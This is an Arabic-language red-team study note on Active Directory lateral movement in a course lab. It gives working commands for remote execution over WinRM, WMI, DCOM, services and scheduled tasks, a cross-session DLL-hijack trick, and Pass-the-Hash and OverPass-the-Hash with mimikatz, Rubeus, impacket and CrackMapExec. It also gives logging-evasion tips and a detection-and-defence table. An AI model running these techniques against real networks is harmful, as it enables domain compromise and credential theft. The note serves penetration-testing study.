# 🔀 Active Directory – Lateral Movement

> 📝 نوتة الـ Lateral Movement في Active Directory: إزاي تتنقّل من جهاز لجهاز وتعيد استخدام الـ credentials (PtH / OPtH / PtT) لحد ما توصل للـ Domain Admin. كل تقنية معاها شرح بالعربي، الأوامر، الأدوات (بادج GitHub)، وتقييم OPSEC.
> 🔗 **استخراج الـ credentials نفسه** (LSASS، SAM/LSA Secrets، Credential Guard، DCSync/NTDS.dit) بقى في نوت مستقلة: [AD-Credential-Dumping](AD-Credential-Dumping.md).
> ⚠️ للاستخدام في اللابات والاختبارات المصرّح بيها فقط.
> 💡 الرسومات المكتوبة `mermaid`: في Notion دوس على الـ block واختار **Preview**.

## 🔑 مفتاح OPSEC

| الرمز | المعنى |
|---|---|
| 🟢 | هادي — صعب الكشف |
| 🟡 | متوسط — ممكن يتسجّل |
| 🔴 | صاخب — بيتكشف بسهولة (MDI / EDR / SIEM) |

---

# 🧭 0. الفكرة: دورة الـ Lateral Movement

```mermaid
flowchart LR
    A[جهاز إنت عليه] --> H[Hunting<br/>فين الأدمنز عاملين logon؟<br/>أنا أدمن فين؟]
    H --> M[Move<br/>PSRemoting / winrs / WMI]
    M --> E[Extract<br/>LSASS / SAM / LSA Secrets / DPAPI / Tickets]
    E --> R[Reuse<br/>PtH / OverPass-the-Hash / PtT]
    R --> A
    R --> DA[Domain Admin ← DCSync]
```

📌 **الفكرة:** الـ Lateral Movement دايرة بتتكرر: تلاقي جهاز عليه credentials أقوى من اللي معاك ← تدخله ← تطلّع الـ credentials ← تستخدمها تدخل الجهاز اللي بعده. كل لفة صلاحياتك بتكبر لحد ما توصل لـ DA.

## أنواع الـ Credentials في AD

| النوع | مثال | بيتستخدم إزاي |
|---|---|---|
| **Plaintext Password** | `P@ssw0rd` | أي حاجة (RunAs، winrs `-p`، `-Credential`) |
| **NTLM Hash** | `b38ff502...` | **Pass-the-Hash** (NTLM) أو **OverPass-the-Hash** (Kerberos بـ RC4) |
| **Kerberos Keys** | `aes256_hmac 6366...` | **OverPass-the-Hash** بـ AES (الأهدى) |
| **Kerberos Tickets** | TGT / TGS (`.kirbi`) | **Pass-the-Ticket** |
| **Certificates** | `.pfx` | **PKINIT** ← TGT (+ UnPAC-the-hash) |

---

# 1️⃣ PowerShell Remoting (WinRM)

## الفكرة

- **PSRemoting** = "psexec على منشطات" بس أهدى وأسرع. بيستخدم **WinRM** (تطبيق مايكروسوفت لـ WS-Management).
- مفعّل افتراضيًا من **Server 2012** ومعاه استثناء في الـ firewall. البورتات: **5985 (HTTP)** و **5986 (HTTPS)**.
- الـ process على الجهاز التاني بيشتغل **high integrity** ← بتاخد **shell elevated** على طول (لو إنت أدمن).
- محتاج تكون **local admin** على الجهاز (أو عضو في Remote Management Users).

![PowerShell Remoting – الطرق المختلفة](images/diag-psremoting.png)
*محتاج local admin (أو Remote Management Users) ← Kerberos لـ `HTTP/target` ← `wsmprovhost.exe` على الهدف (high integrity). **One-to-One** (`Enter-PSSession`، و`New-PSSession` للـ stateful)، **One-to-Many** (`Invoke-Command` بالتوازي)، أو **winrs** على نفس الخدمة من غير PowerShell.*

## One-to-One (تفاعلي)

```powershell
Enter-PSSession -ComputerName dcorp-adminsrv.dollarcorp.moneycorp.local      # shell تفاعلي
$sess = New-PSSession -ComputerName dcorp-adminsrv                              # session محفوظة (stateful)
Enter-PSSession -Session $sess
```

📌 **الشرح:** الـ PSSession **تفاعلية**، بتشتغل في process جديد اسمه **`wsmprovhost.exe`** على الجهاز البعيد، و **stateful** (المتغيرات بتفضل موجودة بين الأوامر).

## One-to-Many (Fan-out) — Invoke-Command

```powershell
# أمر / scriptblock على أجهزة كتير بالتوازي
Invoke-Command -ScriptBlock {Get-Process} -ComputerName (Get-Content C:\AD\Tools\servers.txt)

# سكريبت من ملف عندك
Invoke-Command -FilePath C:\scripts\Get-PassHashes.ps1 -ComputerName (Get-Content servers.txt)

# function محمّلة عندك محليًا ← تتنفذ على الأجهزة البعيدة
Invoke-Command -ScriptBlock ${function:Get-PassHashes} -ComputerName (Get-Content servers.txt)
Invoke-Command -ScriptBlock ${function:Get-PassHashes} -ComputerName (Get-Content servers.txt) -ArgumentList <arg>   # positional args بس

# أوامر stateful بـ Invoke-Command
$Sess = New-PSSession -ComputerName Server1
Invoke-Command -Session $Sess -ScriptBlock {$Proc = Get-Process}
Invoke-Command -Session $Sess -ScriptBlock {$Proc.Name}
```

📌 **الشرح:** `Invoke-Command` **مش تفاعلي** وبينفّذ **بالتوازي** على كل الأجهزة. بيدعم `-Credential` (يوزر/باسورد)، الـ disconnected sessions، والـ background jobs. `${function:Name}` بيبعت كود الـ function نفسها للجهاز البعيد — مش محتاج تنسخ ملفات.

🕵️ **OPSEC:** 🟡 PSRemoting بيدعم **system-wide transcripts** و **deep Script Block Logging** — كل اللي بتكتبه ممكن يتسجّل على الجهاز البعيد. Event **4624** (logon type 3) و **wsmprovhost.exe** كـ parent process.

---

# 2️⃣ winrs و WSMan-WinRM (من غير PowerShell)

[![GitHub](https://img.shields.io/badge/GitHub-bohops%2FWSMan--WinRM-181717?logo=github)](https://github.com/bohops/WSMan-WinRM)

```powershell
winrs -r:dcorp-mgmt cmd                                     # shell بالـ session الحالية (Kerberos)
winrs -r:dcorp-mgmt cmd /c "set computername && set username"
winrs -remote:server1 -u:server1\administrator -p:<PASSWORD> hostname   # credentials صريحة
$null | winrs -r:dcorp-mgmt "<command>"                     # من reverse shell: $null بيحل مشكلة الـ output redirection

WSMan-WinRM.exe <hostname> "<command>" <domain\username> <password>     # credentials صريحة
WSMan-WinRM.exe <hostname> "<command>"                                  # بالـ session الحالية
```

📌 **الشرح:**
- **winrs** بيستخدم نفس بورت WinRM (5985) بس **من غير PowerShell** ← مفيش transcripts ولا Script Block Logging على الجهاز البعيد.
- **WSMan-WinRM** بيستخدم الـ COM object **`WSMAN.Automation`** وبينادي **`Win32_Process.Create`** (WMI) عن طريق WinRM ← process جديد على الجهاز البعيد. الكورس بيستخدم نسخة معدّلة بترجّع الـ output وبتقبل credentials.
- 💡 استخدم **`set username`** و **`set computername`** بدل `whoami.exe` و `hostname.exe` — متغيرات بيئة بدل تشغيل binaries بتتراقب.

🕵️ **OPSEC:** 🟢 / 🟡 أهدى من PSRemoting من ناحية الـ logging، بس الكورس بينبّه إن **winrs ممكن يتكشف بـ MDI**. والـ logon نفسه (4624) بيتسجّل.

## طرق تنفيذ تانية من غير WinRM (WMI / DCOM / Services / Scheduled Tasks)

📌 لو WinRM مقفول أو متراقب، فيه طرق تانية للتنفيذ عن بُعد (كلها محتاجة local admin على الهدف):

```powershell
# ── WMI (بورت 135 + dynamic) ──
Invoke-WmiMethod -ComputerName <target> -Class Win32_Process -Name Create -ArgumentList "cmd /c <command>"
wmic /node:<target> /user:<DOMAIN\user> process call create "cmd /c <command>"
impacket-wmiexec <DOMAIN>/<user>@<target>                      # من Linux – shell تفاعلي (أهدى، مفيش service)

# ── DCOM (بورت 135) – تشغيل عبر COM objects ──
$dcom = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","<target>"))
$dcom.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c <command>","7")
#  COM objects تانية بتنفّذ: ShellWindows، ShellBrowserWindow، Excel.Application (DDE)

# ── Services (بورت 445 – SCM) ──
sc.exe \\<target> create <svcname> binPath= "cmd /c <command>"
sc.exe \\<target> start <svcname>
impacket-psexec / impacket-smbexec <DOMAIN>/<user>@<target>   # من Linux

# ── Scheduled Tasks (بورت 445/135) ──
schtasks /create /S <target> /TN <name> /TR "<command>" /SC ONCE /ST 00:00 /RU SYSTEM
schtasks /run /S <target> /TN <name>
schtasks /delete /S <target> /TN <name> /F
```

📌 **الشرح:** الترتيب من الأهدى للأصخب تقريبًا: **WMI (`wmiexec`)** و **DCOM** (مفيش service بيتعمل) ← **Scheduled Tasks** ← **Services (`psexec`/`sc`)** اللي بتعمل service جديد (Event 7045 = صاخب جدًا). الـ DCOM مفيد لأنه بيستخدم بورت 135 بس وبيتنفّذ تحت process شرعي (`mmc.exe` / `explorer.exe`).

🕵️ **OPSEC:** 🔴 `psexec`/`sc create` (service + 7045). 🟡 `schtasks` (4698) و WMI (Event 4688 بـ parent `WmiPrvSE.exe`). 🟡 DCOM (child غريب تحت `mmc.exe`).

---

# 3️⃣ Cross-Session Activation (DCOM في session يوزر تاني)

📌 **الفكرة:** (اسمها في MSDN: *Session-to-Session Activation with a Session Moniker*) — بتسمح تعمل **COM object جوه logon session تانية** غير بتاعتك. الـ COM classes اللي الـ activation mode بتاعها **"RunAs Interactive User"** بتشتغل **بصلاحيات اليوزر اللي عامل logon على الجهاز**.

![Cross-Session Activation – DCOMRunAs](images/diag-cross-session.png)
*(1) أدمن على الجهاز: `VERSION.dll` في فولدر Windows Photo Viewer ← (2) `qwinsta` ← session ID بتاع الضحية ← (3-4) `DCOMRunAs` بيعمل activate لـ `PhotoAcqHWEventHandler` **جوه session الضحية** ← (5) `rundll32` بيحمّل الـ DLL ← الكود بيشتغل بـ token الضحية.*

```powershell
qwinsta /server:<hostname>                                   # الـ sessions اللي على الجهاز البعيد + الـ IDs
DCOMRunAs.exe <session id> 00F2B433-44E4-4D88-B2B0-2698A0A91DBA <hostname>
```

📌 **إزاي بيشتغل:** الأداة بتعمل activate لـ COM class **`PhotoAcqHWEventHandler`** جوه session اليوزر المستهدف. الـ class دي بتشغّل `rundll32.exe` اللي بيحمّل DLLs منها `C:\Program Files\Windows Photo Viewer\VERSION.dll` ← لو حطيت DLL (proxied) في المكان ده (محتاج admin على الجهاز)، الكود بتاعك **يشتغل في session اليوزر** (مثلًا أدمن دومين عامل RDP) — من غير ما تلمس LSASS خالص.

🕵️ **OPSEC:** 🟡 كتابة DLL في `Program Files` + `rundll32` بـ parent غريب ممكن يتراقب، بس بتتجنّب dump الـ LSASS (أكتر حاجة متراقبة).

---

# 4️⃣ Hunting: فين الأدمنز؟ (قبل ما تتحرك)

[![GitHub](https://img.shields.io/badge/GitHub-Leo4j%2FInvoke--SessionHunter-181717?logo=github)](https://github.com/Leo4j/Invoke-SessionHunter)
[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)

```powershell
. C:\AD\Tools\Invoke-SessionHunter.ps1
Invoke-SessionHunter -NoPortScan -RawResults | select Hostname,UserSession,Access
Invoke-SessionHunter -NoPortScan -RawResults -Targets C:\AD\Tools\servers.txt | select Hostname,UserSession,Access   # أهدى

Find-DomainUserLocation          # PowerView: فين أعضاء Domain Admins عاملين logon
Find-PSRemotingLocalAdminAccess  # أنا أدمن على أنهي أجهزة
```

📌 **الشرح:** **Invoke-SessionHunter** بيقرا الـ sessions من **Remote Registry** (شغالة افتراضيًا) ومش محتاج admin على الأجهزة البعيدة. عمود `Access` بيقولك إنت أدمن على الجهاز ولا لأ. التفاصيل الكاملة للـ hunting في نوتة **AD-Enumeration-Cheatsheet**.

🕵️ **OPSEC:** 🔴 على كل الدومين (MDI بيعرفه) — 🟡 لو حددت ليستة أجهزة بـ `-Targets`.

---

# 5️⃣ Credential Extraction — نوت مستقلة

📌 بعد الـ **Hunting** (قسم 4️⃣ فوق)، الخطوة اللي بعدها إنك **تطلّع الـ credentials** من الجهاز اللي وصلته (LSASS، SAM/LSA Secrets، Service Tickets، أو DCSync/NTDS.dit من الـ DC كله). التفاصيل دي اتنقلت لنوت مستقلة عشان حجمها: **[AD-Credential-Dumping](AD-Credential-Dumping.md)**.

بعد ما تطلّع الـ credentials، ارجع هنا لقسم **6️⃣** تحت عشان تعيد استخدامها (PtH / OverPass-the-Hash / PtT) وتكمل الدايرة.

---

# 6️⃣ إعادة استخدام الـ Credentials: PtH / OverPass-the-Hash / PtT

```mermaid
flowchart TD
    H[NTLM hash] -->|NTLM auth مباشرة| PTH[Pass-the-Hash<br/>sekurlsa::pth – حسابات محلية / DSRM]
    H -->|AS-REQ بـ RC4| OPTH[OverPass-the-Hash<br/>TGT Kerberos]
    K[AES256 key] -->|AS-REQ بـ AES – الأهدى| OPTH
    OPTH --> TGT[TGT]
    T[Ticket .kirbi / base64] --> PTT[Pass-the-Ticket]
    TGT --> ACC[وصول لأي خدمة كـ اليوزر ده]
    PTT --> ACC
```

![كل نوع credential بيعمل إيه](images/diag-cred-reuse.png)
*Plaintext ← أي حاجة. NT hash ← **PtH** (NTLM) أو **OPtH** (TGT بـ RC4 – أعلى صوت). AES256 ← **OPtH** بـ `/opsec` (شكله طبيعي). Ticket ← **PtT**. Certificate ← **PKINIT** ← TGT + NT hash.*

## OverPass-the-Hash (OPtH)

```powershell
# mimikatz / SafetyKatz – محتاج elevation
SafetyKatz.exe "sekurlsa::pth /user:administrator /domain:dollarcorp.moneycorp.local /aes256:<aes256keys> /run:cmd.exe" "exit"

# Rubeus – مش محتاج elevation (بيحط التذكرة في الـ session الحالية)
Rubeus.exe asktgt /user:administrator /rc4:<ntlmhash> /ptt

# Rubeus – محتاج elevation (process جديد مخفي – الأفضل)
Rubeus.exe asktgt /user:administrator /aes256:<aes256keys> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

📌 **الشرح:**
- **OPtH** = تستخدم الـ hash أو الـ AES key عشان تطلب **TGT Kerberos حقيقي** ← بعد كده كل حاجة Kerberos عادي.
- `sekurlsa::pth` و `/createnetonly` بيعملوا process بـ **logon type 9** (زي `runas /netonly`): الـ identity المحلية زي ما هي، بس أي اتصال شبكة بيستخدم الـ credentials الجديدة.
- `/opsec` بيخلّي الـ AS-REQ شبه بتاع ويندوز الطبيعي (pre-auth بـ AES زي العادي). استخدم **AES256** مش RC4 — الـ RC4 في دومين حديث = encryption downgrade بيكشفه MDI.
- `/rc4 ... /ptt` من غير elevation بيستبدل التذاكر في الـ session **الحالية** بتاعتك (هتخسر تذكرتك الأصلية لحد `klist purge` و logon تاني).

## Pass-the-Hash (NTLM)

```text
SafetyKatz.exe "sekurlsa::pth /domain:dcorp-dc /user:Administrator /ntlm:<hash> /run:cmd.exe" "exit"
```

📌 **امتى PtH مش OPtH؟** لما الحساب **محلي** (زي **DSRM** أو local admin على جهاز) ← مفيش Kerberos ← NTLM بس. ⚠️ مع NTLM استخدم **IP** + TrustedHosts + `-Authentication NegotiateWithImplicitCredential` (التفاصيل في نوتة Persistence – DSRM).

### PtH من Linux (impacket / CrackMapExec)

```bash
# بالـ hash مباشرة – مش محتاج plaintext (الـ NT hash بعد النقطتين)
crackmapexec smb 192.168.1.0/24 -u Administrator -H <ntlmhash>        # رُشّ subnet كامل
impacket-psexec  -hashes :<ntlmhash> Administrator@192.168.1.2        # SYSTEM shell (صاخب – بيعمل service)
impacket-wmiexec -hashes :<ntlmhash> Administrator@192.168.1.2        # أهدى من psexec (WMI)
```

📌 **الشرح:** الصيغة `:<ntlmhash>` (الجزء قبل النقطتين = LM فاضي). `wmiexec` أهدى من `psexec` لأنه مش بيعمل service على الهدف. CrackMapExec مفيد عشان تعرف الـ hash ده شغّال كـ admin على أنهي أجهزة في الـ subnet.

🕵️ **OPSEC:** 🔴 `psexec` بيعمل service (Event 7045) = صاخب جدًا. 🟡 `wmiexec`.

🕵️ **OPSEC:** 🟡 OPtH بـ AES + `/opsec` أهدى حاجة. 🔴 RC4 و NTLM PtH بيتكشفوا بسهولة (MDI: "Suspected over-pass-the-hash attack / encryption downgrade").

---

# 🛡️ الكشف والحماية

| التقنية | الكشف | الحماية |
|---|---|---|
| **PSRemoting** | Transcripts، Script Block Logging (4104)، `wsmprovhost.exe` | JEA، تقليل الـ local admins، WinRM بس من admin workstations |
| **winrs / WSMan** | 4624 (type 3) + process creation، MDI | نفس اللي فوق + firewall بين الأجهزة |
| **OPtH / PtH** | 4768 بـ RC4، logon type 9، MDI | AES-only، **Protected Users** للأدمنز، تعطيل NTLM |

📌 كشف وحماية **استخراج الـ credentials نفسه** (LSASS dump، SAM/LSA Secrets، Service Tickets، DCSync) بقى في نوت [AD-Credential-Dumping](AD-Credential-Dumping.md) (قسم 🛡️).

> 💡 **أهم مبدأ (من الكورس):** أسهل كشف لكل ده = **وصول من tier أقل لـ asset أعلى** (مثلًا DA بيعمل logon على سيرفر عادي، أو حساب سيرفر بيكلّم الـ DC بطريقة غريبة). الحماية الحقيقية: **Tiering / Enterprise Access Model** + **Protected Users** + منع الأدمنز من الـ logon على أجهزة الـ tiers الأقل.

---

# 📚 المراجع

- [HackTricks – Over Pass the Hash / Pass the Key](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/over-pass-the-hash-pass-the-key.html)
- [HackTricks – Pass the Ticket](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/pass-the-ticket.html)
- [The Hacker Recipes – Pass the Key](https://www.thehacker.recipes/ad/movement/kerberos/ptk)
- [The Hacker Recipes – Pass the Hash](https://www.thehacker.recipes/ad/movement/ntlm/pth)
- [Microsoft – Session-to-Session Activation with a Session Moniker](https://learn.microsoft.com/en-us/windows/win32/termserv/session-to-session-activation-with-a-session-moniker)

